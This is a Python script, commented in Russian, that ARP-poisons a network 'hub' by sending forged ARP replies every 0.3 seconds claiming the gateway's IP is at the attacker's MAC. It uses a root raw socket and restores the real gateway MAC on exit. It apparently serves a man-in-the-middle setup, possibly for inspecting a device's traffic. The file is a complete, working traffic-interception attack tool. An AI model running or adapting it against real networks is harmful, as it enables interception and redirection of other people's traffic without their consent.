#!/usr/bin/env python3
"""ARP-poison хаба: говорим хабу, что шлюз — это наш хост.

Запускать от root (в проекте — через docker chroot, см. tools/mitm_up.sh).
Все адреса/MAC передаются аргументами (или через env в mitm_up.sh).
При SIGTERM/SIGINT восстанавливает реальный MAC шлюза у хаба.
"""

from __future__ import annotations

import argparse
import signal
import socket
import struct
import sys
import time

_stop = False


def _handle_signal(signum, frame):
    global _stop
    _stop = True


def _mac(value: str) -> bytes:
    raw = bytes.fromhex(value.replace(":", "").replace("-", ""))
    if len(raw) != 6:
        raise argparse.ArgumentTypeError(f"некорректный MAC: {value}")
    return raw


def arp_reply(dst_mac, sender_mac, sender_ip, target_mac, target_ip):
    eth = dst_mac + sender_mac + struct.pack("!H", 0x0806)
    arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2)
    arp += sender_mac + sender_ip + target_mac + target_ip
    return eth + arp


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True)
    ap.add_argument("--our-mac", required=True, type=_mac)
    ap.add_argument("--hub-ip", required=True)
    ap.add_argument("--hub-mac", required=True, type=_mac)
    ap.add_argument("--gw-ip", required=True)
    ap.add_argument("--gw-mac", required=True, type=_mac)
    args = ap.parse_args()

    hub_ip = socket.inet_aton(args.hub_ip)
    gw_ip = socket.inet_aton(args.gw_ip)

    signal.signal(signal.SIGTERM, _handle_signal)
    signal.signal(signal.SIGINT, _handle_signal)
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
    s.bind((args.iface, 0))
    print("hub ARP poison started", flush=True)
    try:
        while not _stop:
            s.send(arp_reply(args.hub_mac, args.our_mac, gw_ip, args.hub_mac, hub_ip))
            time.sleep(0.3)
    finally:
        for _ in range(10):
            s.send(arp_reply(args.hub_mac, args.gw_mac, gw_ip, args.hub_mac, hub_ip))
            time.sleep(0.05)
        print("hub ARP restored", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
